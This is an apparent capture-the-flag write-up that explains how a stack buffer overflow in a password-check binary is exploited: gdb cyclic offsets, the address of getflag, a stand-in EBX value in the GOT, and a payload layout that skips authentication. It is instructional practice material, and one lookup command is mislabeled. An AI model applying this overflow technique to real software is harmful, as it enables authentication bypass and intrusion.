# Challenge `Super Secure System` writeup

- Vulnerability: What type of vulnerability is being exploited
  - Stack Buffer Overflow 
- Where: Where is the vulnerability present
  - The `check_password` function more specifically `strcpy(buffer, password);` to a buffer of different size of password
- Impact: What results of exploiting this vulnerability
  - Allows an attacker to bypass authentication mechanisms and get private information without knowing the password.


## Steps to reproduce

- 1. Analyzing the Crash (Finding Offsets)

  We need to know exactly how many "As" to type before we hit the important registers. We used `gdb` with a cyclic pattern (a generated string of unique sequences like `aaaabaaa...`).

  **Command:**

  ```bash
  gdb ./check
  pwndbg> cyclic 100
  aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
  pwndbg> run
  # (Paste the pattern)
  ```
  `cyclic 100` creates a 100-character string where every sequence of 4 characters is unique. When you overflow a buffer with "AAAAA...", the program crashes, and the Instruction Pointer (EIP) becomes 0x41414141 (AAAA). You know you crashed it, but you don't know exactly which A caused the overwrite.

  **Result:**
  The program crashed (Segfault) because of overflow of the buffer

  ```asm
  EAX  0
  EBX  0x6161616a ('jaaa')
  ECX  0x54
  EDX  0xffffc560 ◂— 'aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaa'
  EDI  0xffffc5e0 —▸ 0xffffc620 —▸ 0xf7f9aff4 (_GLOBAL_OFFSET_TABLE_) ◂— 0x21cd8c
  ESI  0x8048820 (__libc_csu_init) ◂— push ebp
  EBP  0x6161616b ('kaaa')
  ESP  0xffffc590 ◂— 'maaanaaaoaaapaa'
  EIP  0x6161616c ('laaa')
  ```
  This has very useful information:

    * **EIP (Instruction Pointer):** Overwritten with `0x6161616c` ("laaa").
    * `cyclic -l laaa` tells us this is at **offset 44**.
    * **Meaning:** After 44 bytes of input, the *next* 4 bytes we send will overwrite the Return Address.


    * **EBX (Base Register):** Overwritten with `0x6161616a` ("jaaa").
    * `cyclic -l laaa` tells us this is at**offset 36**.
    * **Meaning:** The Saved EBX register is located 36 bytes into our input.

- 2. Finding the addres of getflag

  We cannot guess the password. Instead, we want to jump to the part of `main` that prints the flag, skipping the password check entirely.

  ```bash
  pwndbg> disassemble main

  ```

  We look for the check and the jump:

  ```asm
  0x080487cd: call check_password
  0x080487d5: test eax, eax      
  0x080487d7: je 0x80487f3       ; this is where it jumps if the passwords didn't match

  ```

  We want to skip that jump instrcution (which means we want to pretend the password matched). We look immediately after line:

  ```asm
  0x080487d9: call getflag       ; <--- THIS IS THE ADRESS
  0x080487de: sub esp, 0x8
  ...
  0x080487e9: call printf        ; this where it starts the part printf("Welcome back!...

  ```

  **Force the EIP to be `0x080487d9`, so the program executes `getflag` first to get the value and then it's able to do `printf` with "Welcome..."**

- 3. Fixing the EBX (The "Fake" Address)

  We need to overwrite `EBX` with a valid memory address so the subsequent `printf` (after `getflag`) doesn't crash.

  A safe place to point `EBX` is usually the **Global Offset Table (GOT)**.

  **Command:**

  ```bash
  pwndbg> info files

  ```

  **Result:**
  The `.got.plt` section starts at `0x0804a000`.

  **PROBLEM**
  `strcpy` stops copying when it sees a Null Byte (`0x00`).

  So we will use instead **`0x0804a001`**.

  This points 1 byte inside the GOT. Since `printf` uses `EBX` relative to an offset, shifting EBX by 1 byte just shifts the output string by 1 character. So we will get "elcome back" instead of "Welcome back". This is acceptable collateral damage.

- 4. Script

  We connect like usual and we give this input

  **The Payload Structure:**

  1. **Padding 1 (36 bytes):** "A"s
  2. **Fake EBX (4 bytes):** `0x0804a001`
  3. **Padding 2 (4 bytes):** "A"s
  4. **Target EIP (4 bytes):** `0x080487d9`

- 5. The program thinks we entered a good password and executes prints the flag

[(POC)](super_secure_system.py)